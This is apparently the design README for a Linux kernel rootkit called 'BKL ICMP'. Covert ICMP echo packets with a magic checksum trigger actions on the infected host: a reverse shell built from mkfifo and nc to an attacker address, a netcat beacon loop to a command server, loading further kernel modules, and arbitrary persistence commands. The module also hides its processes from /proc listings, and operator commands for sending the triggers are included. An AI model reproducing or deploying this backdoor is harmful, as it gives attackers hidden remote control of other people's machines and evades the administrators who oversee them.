# BKL ICMP

- trigger: IPv4 ICMP Echo Request, type 8, code 0, linear skb
- cond: ICMP checksum == 0x19291955, seq 0x14XX (XX = action code)
- identifier is patched by sender so checksum becomes 0x1929 (patch_word)
- action payload goes after 8 bytes of ICMP header

actions:
- 0x01 revshell: [ipv4 4B][port u16 BE, opt. 8081] -> `f=/tmp/.f$$; rm -f $f; mkfifo $f; sh -i <$f 2>&1 | nc <ip> <port> >$f`
- 0x02 beacon: [ipv4 4B][port u16 BE][interval u16 BE sec, opt. 10] -> `while true; do echo bkl | nc -w 1 <ip> <port>; sleep <interval>; done`
- 0x03 update: path to .ko (max 200 bytes) -> `insmod <path>`
- 0x04 persistence: shell command (max 2048 bytes)
- 0x05 test: data -> log data_len

- spawn: call_usermodehelper (GFP_ATOMIC, UMH_NO_WAIT, /bin/sh -c)
- PID hidden in on_init, children via sched_process_fork
- pid hiding: getdents64 filters /proc, direct /proc/<pid> still works

tools:
- `sudo ./target/debug/tools <dst_ip> revshell [c2_ip[:port]]`
- `sudo ./target/debug/tools <dst_ip> beacon [c2_ip[:port]] [interval]`
- `sudo ./target/debug/tools <dst_ip> update <path.ko>`
- `sudo ./target/debug/tools <dst_ip> persist <cmd>`
- `sudo ./target/debug/tools <dst_ip> test [hex]`
